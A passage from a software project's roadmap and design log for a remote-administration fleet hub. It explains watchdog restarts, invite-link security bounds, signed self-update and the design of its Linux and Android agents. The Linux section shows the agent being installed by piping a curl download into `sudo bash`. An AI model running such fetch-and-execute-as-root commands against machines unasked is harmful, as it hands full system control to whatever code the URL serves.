  which is not a recovery path anybody walks. Also rejected on the way to the check above:
  keeping the dropped `machine_info` row alive so the merge could be re-run, which leaves a ghost
  machine -- no readings, no agent, no history -- in every list in the console.

### Not done

- Auto-enable (above), and the other two bullets of #19.
- **The agent half has never been compiled or run.** There is no .NET toolchain on the machine
  it was written on and no CI job builds the Windows agent, so `BitLockerReader` is syntax-
  checked and reviewed against the `Win32_EncryptableVolume` documentation and nothing more.
  It was released in agent **3.37.0** on 2026-09-22, riding the same cut as #16 and #18 the
  way #14 and #21 shared one. Compiling it is possible now and was not then; see the hardware
  validation note. Running it against an encrypted volume is still owed.
- **`PrecisionFactor`, `GetLockStatus` and free-space wiping are not read.** The class exposes
  `ConversionStatus` and `EncryptionMethod` as plain properties, which is all the card shows;
  the method forms exist for real-time answers nobody is asking for here.

---

## ✅ 20. Self-healing watchdogs   ·   hub 1.127.0 + agent 3.37.1

FR-04's watchdogs: a service stops, the agent restarts it inside two minutes, and only an
escalation reaches a human. Shipped as `hub/watchdogs.py` + `hub/watchdogs_web.py`, its own
`/watchdogs` page, and an `agent/src/TempMonitorAgent/Watchdog/` loop running every 30 seconds
as `Worker.cs`'s seventh concurrent loop.

**The agent is given desired state, never a condition, and that is the whole design.** The
entry below sequenced this item last on the belief that the rules engine had to grow a second
evaluation site. Building it established that it must not, for three reasons:

- **Two evaluation sites drift silently.** The rules engine's third truth value is UNKNOWN,
  and UNKNOWN exists precisely because a missing or stale reading must not read as healthy.
  An agent-side copy of the engine would have its own idea of staleness, its own clock, and
  no way to be told it had diverged — and the divergence presents as a fleet that looks fine.
- **A condition is not stable under editing.** A rule's meaning depends on the fields it
  reads, the `max_age` on each source, and the author scope pinned at save time. Ticking a
  "evaluate this one locally" box would change what the same sentence means, which is the
  kind of change nobody reads a diff for.
- **`policy.py` already decided this.** Its docstring says the device is never given a rule
  engine, for the same reason. A second answer in the same codebase is worse than either
  answer alone.

So a watchdog is a **separately authored object**, not a rule with a flag, which answers the
second open parameter above. The hub resolves each machine's targets, pins the author's scope
on the row, and hands the agent a flat list of `{id, service, grace_seconds, max_restarts,
window_seconds}`. No condition crosses the wire. What the rules engine lends is its target
grammar (`all` / `machines` / `ad_ou` / `field` / `group`) and `rules.scoped_targets`, re-
intersected at resolution so a watchdog cannot reach a machine enrolled into scope after the
fact.

**Flap protection is a count in a window, not a backoff**, which answers the first open
parameter. `max_restarts` attempts inside `window_seconds` and the watchdog stops trying and
escalates. An exponential backoff was rejected: it never reaches a decision, so a service
that will never start keeps being poked forever and nobody is told. A count reaches a
terminal state (`given_up`) that a human can act on, and it **self-clears** — once the
attempts age out of the window the watchdog resumes on its own, so a bad afternoon does not
need an operator to re-arm it. A restart that *fails* counts toward the limit too; otherwise
a service that cannot start would be retried forever without ever reaching the limit.

**Writing a watchdog needs `manage_rules` AND `issue_commands`.** A watchdog restarts a
service on every machine it reaches, unattended — `restart_process` by another name — and
`MANAGE_RULES` is explicit that it does not carry that. Reusing the two existing capabilities
rather than adding a third avoids a permissions migration; `tests/test_watchdogs_web.py`
asserts the pair on create, edit, delete and the enable toggle, because a gate is only ever
wrong on the route nobody tested.

**There is deliberately no dead-man expiry on the document.** `policy.py` expires what it
hands a device, so a machine cut off from the hub loses the policy. A watchdog does the
opposite on purpose: a machine that cannot reach the hub is exactly when a stopped service
has to come back, so the last document keeps running indefinitely. The cost is that
deleting a watchdog does not disarm an offline machine until it checks in again, which is the
right trade for this feature and the wrong one for policy.

**The flap history is persisted to `watchdogs.json`**, so restarting the agent — or the hub
editing the watchdog — does not hand a flapping service a fresh budget. Editing keeps
per-id local state for the same reason.

The document rides the authenticated heartbeat, content-hash versioned like the config
document. **The presence of `watchdog_version` in the request body is the capability check**:
an older agent never sends the key and is never handed a document it would ignore while the
console reported the machine as covered. That deliberately avoids a `MIN_WATCHDOG_AGENT`
constant, because agent versions move only when `release.ps1` cuts a release.

A watchdog somebody describes in English is drafted through #24 and committed by hand like any
other rule — the drafting path is shared, and the mitigation #17 records holds here too: a
suggestion reaches the script library, never the machine. That drafting path is **not built
here**; #24 owns it.

**Deferred, deliberately.** Watchdog restart counts are not readable as rule fields (that
would re-introduce the coupling this entry spent its length avoiding); escalation is an
ordinary alert, with webhook and email routing left to whatever #16 settles on.

---

## ✅ 22. Invite links   ·   hub 1.95.0

Not from the PRD. Until this, nobody could be *invited*. An operator got access one of three
ways, all of them out of band: an admin hand-edited `ALLOWED_EMAILS` in `.env` and restarted
the hub, an admin typed their address into a permission group's member list, or somebody
upstream put them in a mapped directory group. In every case the admin had to know the
address before they could grant anything, and the person was never told. An invite link is
the missing door: an admin decides what the redeemer gets, hands over a URL, and the person
signs in through it.

**What an invite stores is a list of permission group ids, and nothing else.** The obvious
design — let the invite carry its own capabilities and machine scope — was rejected, because
#8 is explicit that this hub has one authorization model and a second one is the thing to
avoid. An admin who wants a bespoke grant gets a real permission group created for them at
invite time (`invites_web` does that, before the invite, and deletes it again if the invite
is refused). The payoff is that there is no special case anywhere for "somebody who arrived
by link": revocation, machine scope, the permissions cache and the audit trail all work
because a redeemer is an ordinary group member. Membership is written through
`permissions.update_group` rather than with SQL against `permission_group_members`, for the
same reason — a direct INSERT would grant access the running hub could not see until
something else happened to invalidate the cache.

**An invite link is a bearer credential, and console access here is code execution as SYSTEM
on the fleet.** Four bounds, all of them in the model rather than the UI:

- **Seats.** `max_uses` bounds how many DISTINCT people the link admits; 1 is single-use.
  The claim is one conditional `UPDATE ... WHERE used_count < max_uses`, so two people racing
  the last seat cannot both win — the same discipline `apitokens.redeem_grant` uses, and for
  the same reason. Redemption is idempotent per address, so somebody bouncing off the login
  page five times does not spend a five-seat invite.
- **Expiry, optional but defaulted to 7 days.** `expires_at IS NULL` means never and has to
  be chosen deliberately. A link with no expiry and no seat cap was rejected outright: it is a
  standing door for as long as it exists in a mailbox or a chat log.
- **Optional pinned addresses**, checked *before* the seat claim, so a link that reached the
  wrong inbox costs the invite nothing.
- **A creator ceiling.** An invite can never grant more than the admin creating it already
  holds, in capabilities or in machine scope. Without it, an operator with
  `manage_permission_groups` scoped to five machines could mint themselves a link into a
  fleet-wide group — privilege escalation with an audit trail reading as an invitation.

Only the hash of the code is stored, so the row is not worth stealing and the link is shown
exactly once. **An invite can never grant break-glass**: `ALLOWED_EMAILS` stays env-only and
nothing here writes to it.

**Gated on `manage_permission_groups`, not `manage_users`.** An invite hands out
capabilities, so it is group administration reached by a different door; `manage_users` is
documented — in the README, and in `users.py`'s own docstring — as a profile directory that
grants nothing, and gating invites on it would have turned the weakest admin capability into
the strongest one.

**`GET /invite/<code>` is the hub's only unauthenticated console route**, and has to be: it
is seen by somebody who by definition cannot sign in yet. Two rules keep it from being a
reconnaissance surface. It renders only what `invites.preview` returns — the label, who sent
it, and the names of the groups it grants; never the capabilities, the machine scope, the
seat count or the other redeemers (a test pins that key set, so "just add the seat count,
it's useful" fails rather than ships). And the code goes into the SESSION rather than through
the OAuth round trip as a query parameter, which would have put a credential in every
referrer header, proxy log and history entry between the hub and the identity provider.
`_complete_login` pops it, redeems it before the allow-list gate — redemption is what opens
that gate — and pops it on every path, so a code that could not be redeemed cannot linger and
apply to a later sign-in by somebody else on the same machine.

**Preview consumes nothing.** A preview that claimed a seat would spend the invite on the
mail client that fetched the link to render a thumbnail, and the first real person to click
would be refused by an invite that had never met anyone.

**Deleting an invite is not an access change**, exactly as deleting a user profile is not
(#8). The redeemers are permission group members now; that is where access is removed. Revoke
is the default action in the UI because the redemption rows answer "how did this person get
access", and deleting the invite would take the answer with it.

**Open parameters.** Whether a redemption should notify the admin who created the invite —
today the audit trail is the only signal. Whether an invite should be able to name a
directory group instead of an email, for the tenant that would rather not maintain either.
## 🚧 22. Linux agent   ·   `agent-linux/`, released 0.3.0 · signed self-update live from 0.3.0 · PTY terminal built for 0.4.0 · channels in 0.4.1 · process control, patch install, software in 0.5.0

> **Update (2026-11-24, agent 0.5.0) -- the first parity batch is built.** `kill_process` (SIGTERM,
> then SIGKILL after 5 s), `restart_process` (system services only, via `systemctl restart`;
> the unit must sit directly under `system.slice`, because the innermost `.service` of a desktop
> app is `user@<uid>.service`), `install_patches` (apt/dnf, only what is still offered, re-scan
> at once) and the installed-software report (dpkg/rpm). No hub change: every gate reads the
> capability report. Still open, in order: Wake-on-LAN, Files tab, `deploy_package`, journald,
> network sweep, disk usage, watchdog, Snap/Flatpak.

> **Update (2026-11-24, hub 1.184.0) -- channels reach Linux in 0.4.1.** The agent ignored
> `update_channel` until now, so a box set to beta in the console stayed on the stable manifest
> (0.3.0) while 0.4.0 waited in the beta one. 0.4.1 reads the channel by name, as the Windows
> agent does. A 0.3.0 box still needs a one-time bootstrap: the 0.4.1 notes give the line for
> `/etc/fleethub/agent.env`. **Parity backlog, in order:** patch install (apt/dnf, #14), process end/restart,
> software inventory (dpkg/rpm), wake + `ethtool` prepare, journald events (#16), network sweep
> and NICs from `/sys/class/net` (#18), Files tab and folder streaming, `deploy_package` with live
> steps (gate on the capability report, not `MIN_PROGRESS_AGENT`), disk usage, systemd watchdog
> (#20). **Not planned for Linux, Windows by nature:** BIOS/firmware, BitLocker, GPO, Windows
> Update control, ticket tray, remote desktop and virtual display, and the message dialog.

> **Update (2026-10-27, hub 1.169.0) -- the PTY terminal is built**, unreleased until Linux
> 0.4.0 (*Owed locally* item 19). `Fleet/Shell/UnixPty.cs` opens a Unix pty and starts a login
> shell with `posix_spawn` (`POSIX_SPAWN_SETSID`, then the slave opened by path onto fd 0, so it
> becomes the controlling terminal). It is not `forkpty`, which item 5 below assumed: forking a
> multithreaded .NET runtime from managed code is unsafe. The runner, registry, hub calls,
> timings and the shell_open body are `agent-shared/Pty/`, compiled into the Windows agent as
> well (the Windows agent moved onto it in the same change, with no behaviour change; its 747
> tests pass). A port was the first version, and SonarCloud's duplication gate refused it:
> two copies of the hub protocol would let a cursor bug fixed on one platform survive on the
> other. Only the pty is per agent. The console switches on `shell_open` in the capability report, not on
> `MIN_PTY_AGENT`. Still 🚧 for patch install and process end/restart.

> **Status update (2026-09-30) — supersedes the opening below and *The manifest is not in the
> repo*.** `0.3.0` was cut through `release.ps1` (`2afb06d`) with `agent-linux.manifest.json` and
> its `.sig` committed, so a 0.3.0 box updates itself and `install.sh` verifies against a real
> manifest. Machines still on 0.1.0/0.2.0 have no updater and need one hand install (see *Owed
> locally* at the top). Still 🚧 because patch install, process end/restart and a PTY terminal
> are not built. The text below is kept as the history of how the gap went unnoticed.

A Linux counterpart to the Windows agent, in `agent-linux/`. Started 2026-09-05 on
`feat/linux-agent`. Two releases are tagged — `linux-agent-v0.1.0` ("First cut. Unsigned,
untested on real hardware.") and `linux-agent-v0.2.0`, both published 2026-09-06 — so
`install.sh` installs 0.2.0 on a new box, but **a machine that already has the agent cannot
take either one**: the manifest an installed agent updates from is not in the repo, and the
source on `main` is still `0.1.0`. See *The manifest is not in the repo* below. It reports
telemetry, enrolls, heartbeats, and executes `restart`, `shutdown`, `rename` and `run_script`,
streaming a command's output while it runs; it reports what `apt`/`dnf` says is available on
an inventory loop of its own. Full detail in `agent-linux/README.md`.

Installed the same way Windows machines are — `curl -fsSL .../agent-linux/install/install.sh |
sudo bash -s -- --secret '…'` — and `install.sh` resolves its binary exactly as `install.ps1`
does, from the newest GitHub release matching a tag prefix (`linux-agent-v*`, asset
`fleethub-agent`), with one deliberate divergence: it asks for `per_page=100` rather than
reading the default first page. `install.ps1` gets away with the default because `agent-v*` is
the FREQUENT release and is always near the top; the newest `linux-agent-v*` sinks instead, and
past a page boundary the installer would report "no published release" for one that exists.
`linux-agent-v0.1.0` is published; `--binary` still installs a local build with no release at
all.

**No hub change was required**, and that is the design rather than a coincidence. The agent
speaks the existing wire protocol exactly — `/api/report`, `/api/agent/enroll`, heartbeat, the
command channel — and emits the sensor identifiers `extract_diagnostics` already reads
(`/cpu/0`, `/ram`, `/volume/...`), so a Linux machine's overview page populates against today's
hub.

### The version number used to do the gating; the platform does now

`AgentConfig.Version` is `0.1.0`, and it was pinned below the hub's `AGENT_TRAIN_MIN_VERSION`
(`3.0.0`) because every agent reports into one `companion_version` field and the hub read every
value in it as though it belonged to the Windows agent. Three things keyed off that. Two are
fixed:

- `get_advertised_version()` would have advertised the **Windows** agent's signed manifest to a
  Linux box — a `win-x64` binary a Linux agent that took the hint would download and have
  nothing to do with. **The hub now picks a manifest by the platform a machine reports.** That
  is what made a Linux release train possible at all.
- `agents_outdated` counted every machine against the Windows manifest. **It now compares each
  machine against its own train.**
- Every `MIN_*_AGENT` gate in `hub/static/js` still reads `0.1.0` as too old, which is what
  keeps the console from offering a Linux machine the terminal or file browser it cannot
  answer. **Unchanged, and it is the only reason the number is still 0.1.0.** Those gates
  move onto the capability report when there is something to gate -- and the first one has:
  the Processes card trusts a `processes` feature claim (hub 1.133.0, item 4 below).

Enforced by `VersionGateTests`, not just written down: "bring the version in line with the other
components" is a plausible change that would silently start offering features that do not exist.

**Rejected:** starting at 3.35.0 to match the Windows agent. Every gate above would then pass
on a lie, and the machine would be measured against somebody else's release train.

### The manifest is not in the repo, so nothing self-updates

Everything below describes an updater that works and is not reachable. `hub/channels.py`
advertises `agent-linux/agent-linux.manifest.json` (and the beta file beside it) off `main`,
`.gitattributes` pins all four against line-ending rewrites, and `release.ps1` writes and
commits them — but **none of the four has ever been committed**. The only commit that adds
them sits unmerged on `fix/linux-agent-web-installer`.

**It fails as silence, which is why it survived two releases.** `GetByteArrayAsync` on a
missing manifest raises `HttpRequestException`, which `SelfUpdater` catches as the offline
case and logs at **Debug** as `check failed (offline?)`. A box that can reach GitHub perfectly
well therefore looks exactly like one that cannot, forever, at Debug level. The hub's own
version hint for the platform is missing for the same reason, so the dashboard has nothing to
call a Linux machine outdated against.

`AgentConfig.Version` says the same thing from the other end: still `0.1.0` with
`linux-agent-v0.2.0` tagged. The two-file pair moves only through `release.ps1`
(`VERSIONING.md`), and that tag was cut without it.

**The fix is a release, not an edit.** The manifest is signed with the fleet's offline Ed25519
key, so it has to come out of `agent-linux/release.ps1 -Version x.y.z` on the machine holding
that key; a hand-written json is a file every agent correctly refuses, and committing one would
turn a silent no-op into a fleet-wide `manifest signature invalid`. Until that release is cut,
a Linux box is upgraded by re-running `install.sh`, and the `#22 self-update` row of the
hardware-validation table cannot be exercised.

### Signed self-update

Ported from the Windows agent, with three differences and no fourth. The restart is systemd's
(`Restart=always`, so the exit code is a marker in the journal rather than a contract); the swap
is the same rename-aside sequence, because Linux lets a running binary be renamed just as
Windows does; and the staged file needs its mode set before it moves into place, since a
downloaded file is `0600` and a `0600` binary at `ExecStart` is a service that cannot start on a
machine that has just renamed away the one that worked.

Everything else is deliberately identical, including the parts that look like caution: the
manifest signature is verified fail-closed before anything is parsed, the download is verified
against the **signed** sha256 and then re-verified from disk, and the previous binary survives
boot and is deleted only once the new one has reached the hub. That last one is the Windows
agent's hardest-won lesson — treating "the process started" as "the update succeeded" deletes
the only artifact that could undo a build which starts but cannot reach the hub, on every
machine at once.

**The trust root is the fleet's offline key, not GitHub.** The same Ed25519 key signs this
manifest, the Windows agent's and the client's, so the download itself is untrusted: the binary
can come from anywhere as long as it hashes to the value inside a signed manifest. A compromised
hub can move a machine between channels; it cannot point one at a binary of its choosing.

`release.ps1` is a sibling of the Windows agent's, which answers the open parameter below.

### Rejected alternatives

- **A Python daemon** (the hub is Python) or **a fresh Go binary.** The hard part of an agent is
  the protocol, not the platform code: enrollment identity that must survive a restart or the
  fleet gains a duplicate, an offline buffer that backfills without lying about timestamps,
  poll holding that must stay inside the 90-second offline window. All of it is written,
  reasoned about and deployed. C# reuses the reasoning, and `dotnet publish` gives the same
  self-contained single-file deployment shape as the Windows agent.
- **Extracting a shared `TempMonitorAgent.Core` first.** That means moving files of an agent
  installed on every managed Windows PC that self-updates from a signed manifest. The blast
  radius is a fleet that silently stops updating. The wire shapes are duplicated for now; the
  hub's field names keep the copies honest, and a shared core is earned once this has a release
  train of its own.
- **Hardening the systemd unit** (`ProtectSystem`, `PrivateDevices`, …). Every one of those
  breaks the agent's actual job — it reads `/sys` and `/proc`, and `run_script` exists so an
  operator can change the system. Sandboxing a remote-administration agent away from the system
  it administers is theatre. What bounds it is the hub's authorization.
- **A capabilities-only service user instead of root.** The set needed (`CAP_DAC_READ_SEARCH`
  for the DMI serial, plus whatever an arbitrary operator script needs) is root with extra steps
  and a false sense of containment. The DMI serial is not optional: `/sys/class/dmi/id/product_serial`
  is `0400`, and that serial is how `resolve_serial_group` collapses the duplicate a `rename`
  creates.

### Two hub-side gaps, now closed (hub 1.123.0)

Both were worked around in the agent rather than in the hub, on the grounds that neither was
urgent enough to justify a hub push on the agent's own branch. They were fixed together with
the first slice of the list below, because that slice touched the hub anyway.

1. **`run_script`'s `shell` enum was `("powershell", "cmd")`** — Windows-shaped, because until
   then every machine that could receive one was Windows. It now names all four
   (`hub/fleet.py` `COMMAND_PARAMS`), so a rule action can say `bash`; `rules._validate_action`
   reads exactly that tuple and used to refuse the value outright. **The agent's substitution
   stays**: an old rule, and an operator who never changed the default, still arrive saying
   "powershell", and the result's first line still says what actually ran. The default is
   still `powershell`, because the fleet is overwhelmingly Windows and a default nothing there
   understands would be the same bug pointed the other way. **The Windows agent now refuses
   `"bash"` and `"sh"`** (`RunScriptExecutor.IsLinuxOnlyShell`, agent source, unreleased):
   before, `ShellSessionManager` mapped every unknown shell to PowerShell, so a bash rule aimed
   at the wrong machine ran through PowerShell, half-worked, and reported success. It now fails
   with the reason before any shell is created; `powershell`, `cmd` and the `batch`/`bat`
   aliases are unchanged. Rides the next Windows agent release; `RunScriptShellTests` compiles
   from Linux and has not been run.
2. **`_OS_MATCHES` missed the distributions that never say "Linux".** "Pop!_OS 22.04 LTS",
   "elementary OS", "Zorin OS", "NixOS", "EndeavourOS", "Deepin", "Solus", "KDE neon" and
   "Raspbian" all bucketed as `unknown`, which put managed machines in the Dashboard's
   leftovers pile beside the ones nothing is known about. The needle list is widened.
   **Rejected, and worth recording because it is the better-shaped fix:** bucketing on
   `/etc/os-release`'s `ID_LIKE` (a field no agent sends, so it needs a wire change, a column
   and a migration to reach `normalize_os`), and bucketing on the platform the agent now
   reports on its heartbeat (`capabilities.platform_of` is a per-machine DB read, in a
   function whose contract is that it costs no round-trip). The needles cost nothing and fail
   the way this bucketing already fails everywhere else -- as `unknown`, never as wrong.

### Next, in order

Two of these landed together with the hub fixes above, on `main` but **not in a release**:
`AgentConfig.Version` is still `0.1.0` and the two-file version pair moves only through
`release.ps1` (`VERSIONING.md`), so an installed Linux box does not have this code until one
is cut. Neither needed a hub change beyond the patch sources named below.

1. ~~**Live command output streaming**~~ — done. `OutputStreamer` is the Windows agent's,
   ported unchanged, and `Worker.RunCommandAsync` flushes it **before** reporting the result:
   the console stops polling for output the moment a command reaches a terminal status, so a
   result that lands first silently eats the tail an operator was reading. `ProcessRunner`
   puts back the newline that `OutputDataReceived` strips, because the streamer appends what
   it is given verbatim -- a producer of partial lines would be corrupted by one added per
   call. **No console change was needed and none was made:** `fleet-terminal.js` polls
   `/api/fleet/commands/<id>/output` for any agent. `MIN_STREAMING_AGENT` (3.1.0) gates the
   hint above the box and the interactive affordances. **The follow-up** gates the stale
   `run_script` refusal warning and interactive affordances using the agent capabilities
   report rather than a version number alone: agents that report `run_script` support see
   no warning, while agents that genuinely lack it keep the existing message. For agents
   that do support it but fall below `MIN_STREAMING_AGENT`, a Linux-specific caption
   replaces the refusal wording so operators are not misled. It is a caption, not a refusal,
   which is why this shipped without it.
2. **Signed self-update.** The Ed25519 manifest verification ports one-to-one, but it needs its
   own manifest, its own channel and a `release.sh` moving the two-file version pair. Until
   then an upgrade is `install/install.sh` run again, and the trust root for a download is
   GitHub plus TLS rather than the fleet's offline key — which is the reason to keep this to a
   pilot machine. **Do not point this agent at the Windows manifest.**
3. ~~**Patch inventory** (`apt`/`dnf`)~~ — done, #14's Linux half, reporting only.
   `PatchScanner` asks `apt-get -s -o Debug::NoLocking=true upgrade` or `dnf -C check-update`
   on the agent's new inventory loop, six-hourly, change-only, and the heartbeat carries the
   result. **Nothing refreshes an index**: a refresh is a network call that takes the package
   manager's lock, and the machine's own `apt-daily.timer` / `dnf-makecache.timer` already
   does it. `hub/patches.py` gained `apt` and `dnf` as `SOURCE_KINDS` with their catalog
   entries.
   - **A package NAME is the uid, not name+version.** An approval is a statement about a
     package, and a version-keyed uid would expire at every upload to the archive while
     leaving a `machine_patches` row that never disappears -- which is exactly the absence
     `confirm_from_inventory` reads as "it installed".
   - **`upgrade`, not `full-upgrade`**: the difference is the packages that can only be
     upgraded by removing something else, and a console that lists one is offering a trap.
   - **Installing is deliberately not implemented.** The agent's capability report names four
     commands and `install_patches` is not one, so `fleet.create_command` refuses it — which
     is what stops the patch scheduler queuing an install a Linux box cannot answer. Doing
     the install half means `PatchInventoryReporter.Invalidate()` (already there and
     uncalled) and an executor; the classification is honest enough for approvals today.
   - **Classification is honest about what it does not know.** apt reads `security` out of
     the origin list (`jammy-security`, `Debian-Security:…`); dnf has no advisory data in
     `check-update`, so a second `check-update --security` marks what it can and everything
     else stays `unknown` rather than being filed as `other` as though something had decided.
   - **Reboot-required is a kernel-package name match and nothing more.** Neither manager
     reports it before an install; `/var/run/reboot-required` is a fact about the machine
     afterwards. Flagging every `openssl` bump would train people to ignore the flag.
4. ~~**Process list**~~ — done in source, unreleased (hub 1.133.0 for the console half).
   `Telemetry/ProcessReader.cs` walks `/proc` and `ProcessReporter` samples only while the
   hub says somebody is watching, through the same `/api/agent/processes/wanted` poll and
   heartbeat flag the Windows agent uses; the wire shape is the Windows one field for field.
   **Verified end to end in a container**: the real agent enrolled against a real hub,
   reported the feature, and delivered 85 processes three seconds after a watch opened.
   Decisions worth keeping:
   - **The gate moved onto the capability report, as this entry said it would "when there
     is something to gate".** The agent claims a `processes` feature
     (`capabilities.FEATURE_PROCESSES`), and `processes.js` trusts the claim before it
     consults `MIN_PROCESS_AGENT`; a Windows PC reports no capabilities, so it falls through
     to the version check exactly as before. The version number was not touched, which is
     the whole point of `VersionGateTests`.
   - **CPU is a share of the whole machine** (process tick delta over the aggregate `cpu`
     line's delta), the Task Manager meaning the Windows card already shows, so a Linux box
     and a PC read the same on one card.
   - **Identity is (pid, starttime)**, so a reused pid does not inherit its predecessor's
     ticks; **comm is found by the last close paren**, because a process can name itself
     `a) R 1 2 (` and a space split would shift every field after it. Both are tested.
   - **Services come from the cgroup** (`.../system.slice/<unit>.service`), not D-Bus -- a
     file read per process instead of a second IPC stack for a label.
   - **The test caught a real bug before it shipped**: `/proc/<pid>/status` writes
     `VmRSS:\t 5120 kB`, and splitting on spaces alone read every process as 0 MB.
   - **Listing only.** `kill_process` / `restart_process` are not implemented, the capability
     report does not claim them, and the card's context menu is now hidden for any machine
     whose report leaves both out -- rather than offering End task and earning a refusal.
   Owed: the Linux agent release (see *The manifest is not in the repo* above -- this rides
   the same cut), and a look at the card against a real distribution with systemd, where the
   services column fills in.
5. ~~**PTY terminal** (`MIN_PTY_AGENT` 3.15.0) — `forkpty` in place of ConPTY.~~ Built for
   0.4.0 with `posix_spawn` rather than `forkpty`, and gated on the capability report rather
   than `MIN_PTY_AGENT` -- see the 2026-10-27 update at the top of this entry.
6. GPU and fan sensors. Remote view/control (#2) is a long way off and may never be worth it.

**Known limitation, now fixed.** The volume walk used `DriveInfo.GetDrives()`, which
`statfs()`es every mount point — so a hung NFS or CIFS mount blocked it before the
filesystem-type filter could reject it and the telemetry loop stalled, silently, on a machine
that stayed online and answerable throughout. `MountTable` now reads `/proc/self/mounts`,
which the kernel serves out of the table it already holds, so a dead mount of the wrong type
is filtered out before anything touches it; the survivors are `statfs`'d in parallel on the
thread pool with a two-second deadline. **The deadline is not the interesting half** — a
`statfs` on a hung mount is uninterruptible, so the probe thread stays blocked until the
server returns, and what stops that costing a thread per five-second tick is that a mount
with a probe still in flight is never probed again.

**Answered (was an open parameter).** The Linux agent keeps a line of its own rather than
joining the 3.x train. Joining would have meant one number that has to mean two things: a
position on the Windows agent's feature timeline and a position on this agent's. The hub reads
the platform instead, so both can be true at once and neither has to lie. `release.ps1` is a
sibling of the Windows agent's, not a fourth thing.

---

## 🚧 23. Android agent   ·   `agent-android/`, released 0.2.3 (stable)

An Android counterpart to the Windows agent, in `agent-android/`. Started 2026-09-06 on
`feat/android-agent`, and **released**: `0.2.0` (beta, 2026-09-09) is the release where it
stopped being a thermometer — locate, app inventory and policy, time restrictions, lock,
wipe, self-update — then `0.2.1` (beta, 2026-09-10), `0.2.2` (beta, 2026-09-15) and
**`0.2.3` (stable, 2026-09-15)**, which is what `agent-android.manifest.json` points at.
0.2.1 and 0.2.2 could not enroll at all — release shrinking switched off the serializer the
agent writes its credential with — so a device on either needs a hand install; 0.2.3 is the
fix, and 0.1.0 predates self-update and cannot pull anything on its own either. Per-release
detail in `agent-android/release-notes/`.

Validated on real hardware: a Samsung Galaxy A15 on Android 16 enrolled, reported telemetry
the hub accepted, and answered a command. Release-signed with the fleet's own Android
keystore; the protocol half has 93 tests. Full detail in `agent-android/README.md`.

**No hub change was required**, same as #22 and for the same reason: the agent speaks the
existing wire protocol exactly and emits the sensor identifiers `extract_diagnostics` already
reads (`/cpu/0`, `/ram`, `/volume/...`), so an Android device's overview page populates against
today's hub. The version gate below is what keeps it that way.

**This is not #11's Android build.** That is the *operator's* client — the console in a pocket,
scoped in detail under #11 phase 2 and still gated on the Windows client having talked to a real
hub. This is a *managed endpoint*: a phone or tablet that appears in Inventory next to the PCs.
The two share a platform and nothing else.

### The version number used to do the gating; the platform does now

`AgentConfig.Version` is `0.2.3`, and the number is free to move because nothing gates on it
any more. It was pinned below `AGENT_TRAIN_MIN_VERSION` (`3.0.0`) for three reasons, and all
three are now answered: the hub picks a release manifest by the platform a device reports, the
`agents_outdated` tally compares each machine against its own train, and the console's
`MIN_*_AGENT` gates gave way to the capability report (*Console gating*, hub 1.106.0) — which
is what the paragraph below always said would release the number. An agent's version is a
sentence about time; what a phone can never do is a fact about the platform, and the two are
now asked separately.

That remaining one matters more here than on Linux. There, the console withholding a terminal or a
file browser hides something merely *unimplemented*. Here it hides something **impossible**:
Android has no shell for an app to run a script in, no API to reboot, and no way to see another
app's processes. There is no future version of this agent that could answer those, so the gate
is not a staging mechanism, it is permanent.

It also has a release train of its own now (roadmap #22): `release.ps1`, an
`agent-android.manifest.json` signed with the same offline key as the other two, and a
self-update that is nothing like theirs. A Windows or Linux agent replaces a file and restarts;
an Android app hands its own next APK to the platform's package installer, which is a **Device
Owner** power — without device ownership `commit()` raises the system installer UI, which on a
phone in a drawer is an update waiting forever behind a dialog nobody will tap. The platform
then kills the process to replace the app, so the agent comes back through
`ACTION_MY_PACKAGE_REPLACED` rather than by resuming, and the attempt counter is written
**before** the install because nothing after it runs.

**Two signatures, and they are not the same signature.** The APK is signed with the fleet's
Android keystore, which is what lets it replace the installed app at all; the manifest is signed
with the offline Ed25519 release key, which is what makes the download untrusted. Somebody
holding the keystore would pass Android's check and still fail the agent's. Re-signing with a
different key is unrecoverable in a way it is not on the other two: that certificate is what the
provisioning QR's checksum covers *and* what Android checks before replacing the app, so a new
key invalidates every printed code and makes every installed agent refuse the update at once.

This is the **fifth** version line in the repo, and the first with **three** files to keep in
step: `AgentConfig.Version`, the Core csproj's `<Version>`, and the Android csproj's
`<ApplicationDisplayVersion>`, which is what a phone's own app-info screen shows.
`VersionGateTests` holds all three, and deliberately leaves `<ApplicationVersion>` out — that is
the integer Android sorts upgrades by, a build counter with no relationship to a dotted version.

### Two projects, not one

`FleetHubAgent.Core` (plain `net10.0`) holds the protocol, the loops, machine naming, the
dispatcher and `rename`; `FleetHubAgent.Android` (`net10.0-android`) holds the foreground
service, the readers and the setup screen.

**Forced, not chosen.** A `net10.0-android` project cannot be referenced by an xunit project on
a Windows workstation — it needs the workload to restore and a device to run a test on. Had the
protocol lived in the app project, testing it would have required hardware, which in practice
means it would have had no tests. As split, the dangerous half has 88 tests that run with
nothing installed but the .NET SDK.

This is **not** the shared core `agent-linux/README.md` rejects; that rejection is about
refactoring `agent/`, which is deployed on every managed PC and self-updates from a signed
manifest. Nothing here touches it, and the wire shapes are still duplicated rather than shared.

### What Android costs, honestly

- **Temperature is usually the BATTERY's.** `/sys/class/thermal` is SELinux-blocked on most
  modern devices and `HardwarePropertiesManager` is system-only, so the reader tries the thermal
  zones and falls back to battery temperature. That is a real measurement — a phone in a hot
  van, a tablet in a sealed enclosure, a failing cell — but it is not a CPU temperature, so the
  sensor is labelled `Battery` and the agent logs which source it charted.
- **`serial_number` is the SSAID, not a serial.** `Build.getSerial()` needs a signature-level
  permission, so no normal build reads a hardware serial on any device since Android 10. The
  SSAID is unique per device *per app-signing key* — which makes the Android keystore **fleet
  state**, alongside `BACKUP_MASTER_KEY` and the Ed25519 key: re-signing the APK makes every
  device in the fleet look like a new machine at once.
- **`rename` changes what the device reports, not a hostname**, and refuses outright on a device
  with no usable SSAID rather than renaming into a duplicate the hub can never merge.
- **The default machine name cannot be `Build.MODEL`.** It is a marketing name shared by every
  unit of a model, and thirty tablets reporting `Pixel Tablet` would collapse into **one**
  machine overwriting itself, not thirty confusingly-named ones. The derived name carries eight
  characters of the stable id for that reason, and `MachineNamingTests` is what keeps it there.
- **A foreground service with a permanent notification is the only way to keep running.**
  WorkManager's floor is fifteen minutes and JobScheduler's is longer under Doze; both would put
  a device far outside the hub's 90-second online window.

### The hub change it needed — done in 1.98.0

`_OS_MATCHES` had no `android` bucket, so every Android device counted as `unknown` on the
Dashboard. The agent reports `Android 16` honestly rather than smuggling "Linux" into the
caption — which would be defensible for an Android kernel, and would file phones in with the
servers while showing an operator a string the device never said. The bucket is now there,
